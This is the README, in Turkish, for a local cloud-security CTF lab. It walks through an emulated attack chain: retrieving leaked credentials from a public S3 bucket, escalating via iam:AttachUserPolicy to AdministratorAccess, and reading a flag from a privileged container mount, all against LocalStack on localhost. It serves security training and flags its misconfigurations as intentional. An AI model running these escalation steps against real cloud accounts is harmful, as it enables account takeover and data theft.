# ☁️ Cloud Security Lab v2

> Yerel AWS emülasyonunda S3 sızıntısından IAM privilege escalation'a, oradan izole privileged container escape'e uzanan 3 aşamalı cloud security CTF.

**Windows / Linux / macOS · AWS hesabı gerekmez · Docker Desktop + LocalStack + Terraform**

## 🎯 Labın amacı

Bu lab, gerçek AWS hesabına veya gerçek bir sunucuya dokunmadan şu saldırı zincirini uygulamalı olarak öğretir:

```text
S3 Misconfiguration
        ↓
Leaked Credentials
        ↓
IAM Privilege Escalation
        ↓
Privileged Container
        ↓
Container Escape Concept
        ↓
FLAG
```

### Labın sonunda ne kazanırsın?

- S3 public exposure ve hassas dosya keşfi
- AWS CLI ile LocalStack kullanımı
- IAM privilege escalation mantığı
- Docker privileged container riskleri
- Container içinden mount edilmiş lab filesystem'ini analiz etme
- Terraform ile güvenlik laboratuvarı altyapısı kurma
- LocalStack ile AWS servislerini yerelde test etme

---

# 🪟 Windows — hızlı başlangıç

## 1. Docker Desktop

Docker Desktop'ı kur ve aç. Linux containers kullanıldığından Docker Desktop'ın Linux container ortamı hazır olmalıdır.

## 2. Terraform

Terraform 1.5+ kur.

## 3. Repo

```powershell
git clone https://github.com/hinula/cloud-securitylab.git
cd cloud-securitylab
```

Bu v2 klasörünü mevcut repoya koyduysan doğrudan o klasörde çalıştırabilirsin.

## 4. Labı başlat

```powershell
.\setup.ps1
```

Script otomatik olarak:

1. Docker ve Terraform'u kontrol eder.
2. LocalStack'i başlatır.
3. LocalStack'in hazır olmasını bekler.
4. Terraform ile S3 + IAM kaynaklarını oluşturur.
5. Vulnerable container'ı ve CTF arayüzünü başlatır.
6. Sonunda otomatik health check çalıştırır.

## 5. CTF arayüzü

Tarayıcıdan:

**http://localhost:8090**

LocalStack:

**http://localhost:4566**

---

# 🔍 Ortamı kontrol et

Bir sorun olduğunu düşünüyorsan:

```powershell
.\verify.ps1
```

Örnek:

```text
[✓] Docker CLI
[✓] Terraform
[✓] Docker Engine
[✓] LocalStack container
[✓] Vulnerable app container
[✓] CTF interface container
[✓] LocalStack HTTP :4566
[✓] CTF UI HTTP :8090

STATUS: READY
```

---

# 🔄 Labı sıfırla

Normal reset:

```powershell
.\reset.ps1
```

Tamamen temizle (Docker volumes dahil):

```powershell
.\reset.ps1 -Wipe
```

Sonrasında:

```powershell
.\setup.ps1
```

---

# 🐧 Linux / macOS

```bash
chmod +x setup.sh reset.sh
./setup.sh
```

Kontrol:

```bash
./reset.sh
```

Tam temizleme:

```bash
./reset.sh --wipe
```

---

# 🧩 Aşamalar

## Stage 1 — S3 Misconfiguration

LocalStack üzerindeki public bucket'ı keşfet:

```bash
aws s3 ls --endpoint-url http://localhost:4566
aws s3 ls s3://cloudsec-public-assets/ --recursive --endpoint-url http://localhost:4566
```

Sızmış `.env` dosyasını indir:

```bash
aws s3 cp s3://cloudsec-public-assets/config/.env . --endpoint-url http://localhost:4566
```

> Windows PowerShell'de AWS CLI kullanacaksan credentials'ı `.env` dosyasındaki değerlerle `$env:AWS_ACCESS_KEY_ID` ve `$env:AWS_SECRET_ACCESS_KEY` değişkenlerine aktarabilirsin.

## Stage 2 — IAM Privilege Escalation

`.env` içindeki test credentials ile LocalStack IAM API'sine bağlan.

Kullanıcıya kasıtlı olarak verilen tehlikeli izin:

```text
iam:AttachUserPolicy
```

Örneğin:

```powershell
aws iam attach-user-policy `
  --user-name cloudsec-dev-user `
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess `
  --endpoint-url http://localhost:4566
```

## Stage 3 — Container Escape Concept

Lab container'ı kasıtlı olarak privileged çalışır ve `/host` altında **Docker-managed, izole bir lab volume** görür.

```powershell
docker exec -it cloudsec-vulnerable-app sh
```

Sonra:

```sh
cat /host/root/flag.txt
```

Bu v2 sürümünde özellikle host bilgisayarın gerçek `C:\` veya `/` kökünü container'a bağlamıyoruz. Böylece Windows kullanıcılarının makinesini riske atmadan privileged-container/mount güvenliği konsepti korunuyor.

---

# 🎉 Completion + Certificate

Final flag doğru girildiğinde CTF arayüzü:

- 3 aşamayı tamamlandı olarak gösterir.
- %100 progress gösterir.
- Completion süresini gösterir.
- Tebrikler ekranını açar.
- İsim girmene izin verir.
- Unique bir `CSL-V2-XXXXXX` certificate ID üretir.
- Öğrenilen becerileri gösteren eğlenceli bir completion certificate oluşturur.
- Tarayıcının **Print → Save as PDF** özelliğiyle PDF olarak kaydedilebilir.

Bu resmi bir mesleki sertifika değildir; labı tamamladığını gösteren eğlenceli bir başarı belgesidir.

---

# 🛡️ Güvenlik notu

Bu proje yalnızca yerel eğitim amacıyla tasarlanmıştır.

- S3 public policy kasıtlıdır.
- IAM privilege escalation izni kasıtlıdır.
- `privileged: true` kasıtlıdır.
- Lab container'ındaki `/host` mount'u kasıtlıdır.
- Gerçek AWS hesabı veya gerçek credentials kullanma.
- Labı production Docker ortamında çalıştırma.

**Önemli v2 değişikliği:** Eski sürümde kullanılan `/:/host` mount'u kaldırıldı. Bunun yerine yalnızca Docker-managed `lab_host` volume'u kullanılıyor. Bu, Windows/Docker Desktop ortamında gerçek host dosya sisteminin lab container'ına açılmasını engeller.

---

# 📁 Proje yapısı

```text
cloud-securitylab/
├── README.md
├── docker-compose.yml
├── setup.ps1
├── verify.ps1
├── reset.ps1
├── setup.sh
├── reset.sh
├── .gitignore
├── ctf/
│   └── index.html
└── terraform/
    ├── main.tf
    ├── variables.tf
    ├── s3.tf
    ├── iam.tf
    └── outputs.tf
```

---

# 🚀 Hack the Cloud. Learn the Escape.
